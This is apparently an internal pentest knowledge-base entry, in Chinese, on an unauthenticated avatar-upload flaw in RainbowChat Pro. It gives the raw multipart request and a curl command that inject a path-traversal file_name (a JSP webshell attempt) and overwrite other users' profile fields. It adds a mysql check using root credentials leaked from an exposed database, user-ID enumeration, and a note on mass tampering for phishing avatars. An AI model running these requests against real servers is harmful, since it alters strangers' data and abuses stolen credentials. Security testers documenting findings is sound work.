# RainbowChat /rainbowchat-pro/UserAvatarUploader 未授权上传 + file_name 直写库

## 0. 结论一句话
零认证即可上传，且 `file_name` / `user_uid` 两个表单字段被服务端完全信任：
`file_name` 原样写入生产库 `chat_pro.missu_users.user_avatar_file_name`，
`user_uid` 决定改谁的资料。→ 未授权任意用户资料字段篡改（可批量）。
带 `../` 的穿越串只进 DB、未落到 webroot（404），不构成 RCE。

## 1. 前置条件
- 目标跑 RainbowChat，`/rainbowchat-pro/UserAvatarUploader` 可达（Tomcat 容器化）。
- 需要一个**存在**的 user_uid：同站 `POST /rainbowchat-pro/rest_post`
  （processorId=1008 / jobDispatchId=3 / actionId=23）零鉴权枚举得到。
- 本机若有 HTTP 代理，命令一律 `--noproxy '*'`（python 用 `proxies=None`），
  否则返回代理页 / 空包 → 假阴性。
- 落库复核需要 DB 凭据（同站 ShortVideoDownloader 读 `WEB-INF/classes/c3p0.properties`
  拿到，见 KB `rainbowchat-config-cred-leak-exposed-mysql-public-readwrite`），口令 `<REDACTED>`。

## 2. 请求原文（Step1：无鉴权上传）
```
POST /rainbowchat-pro/UserAvatarUploader HTTP/2
Host: <IM_HOST>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="zz292.jpg"
Content-Type: image/jpeg

zz292test
------X
Content-Disposition: form-data; name="file_name"

../../../../usr/local/tomcat/webapps/rainbowchat-pro/zz292.jsp
------X
Content-Disposition: form-data; name="user_uid"

400215
------X--
```
回显：`HTTP/2 200` + `content-length: 0`（无 Cookie / Token / Authorization 也能收到）。

curl 等价：
```
curl -sk --noproxy '*' -D- -X POST "https://<IM_HOST>/rainbowchat-pro/UserAvatarUploader" \
  -F "file=@u2.txt;filename=zz292.jpg;type=image/jpeg" \
  -F "file_name=../../../../usr/local/tomcat/webapps/rainbowchat-pro/zz292.jsp" \
  -F "user_uid=400215"
```

## 3. Step2：落库复核（这才是实锤）
```
mysql --defaults-extra-file=.my.cnf -h <IM_HOST> -P 3309 \
  -e "select user_uid,user_avatar_file_name from chat_pro.missu_users where user_uid=400215"
```
输出：
```
400215  ../../../../usr/local/tomcat/webapps/rainbowchat-pro/zz292.jsp
```
→ 请求可控字符串被**原样**写进生产业务表用户资料字段。
（凭据 `<REDACTED>`，root，来自同主机 3309 公网暴露的 MySQL 8.3.0。）

## 4. Step3：穿越能否 getshell（实测不能）
```
GET /rainbowchat-pro/zz292.jsp?c=id HTTP/2
Host: <IM_HOST>
```
→ `HTTP/2 404`（RainbowChat 自研 404 页）。
推断：上传写盘基准目录不是 webroot，或 IO 层对路径做了规整；
`file_name` 的价值在「直写 DB」，不在「写文件到任意路径」。

## 5. 对照组（避免误判）
| 请求 | 回显 | 含义 |
|---|---|---|
| `/rainbowchat-pro/FileUploader4Web` | 500 `saveToDir == null!` | 同类上传入口但目录未配置 |
| `/rainbowchat-pro/admin/app-release-api/client-config` | 401 `请先登录发布后台` | 后台接口有鉴权 |
| `/rainbowchat-pro/admin/app-release-api/status` | 200 | 公开项，别当未授权 |

## 6. 判据汇总
- 成立：匿名 POST → 200/0 字节，且 DB 里对应 user_uid 的 `user_avatar_file_name` 变成提交值。
- 只有 200/0 但 DB 未变 → 不算（可能 user_uid 不存在或被静默丢弃）。
- 404 取 JSP → 穿越未落地，按资料篡改面定级。

## 7. 副作用与收尾
- 会真改业务字段。测试前后要能恢复：
  - 事先用不存在的 user_uid 打基线；
  - 事后从 binlog 的 `Update_rows` **before-image** 取原值回滚
    （missu_users table_id=90，原值事件位于 pos 487,385,625–487,754,919 区间，
    对应 event offset 1,838,000–1,840,000）；
  - 或从业务侧（客户端改头像）覆盖回去。
- 批量面：对枚举出的 uid 列表循环 Step1 即可批量篡改头像路径（钓鱼头像替换 / 脏数据）。
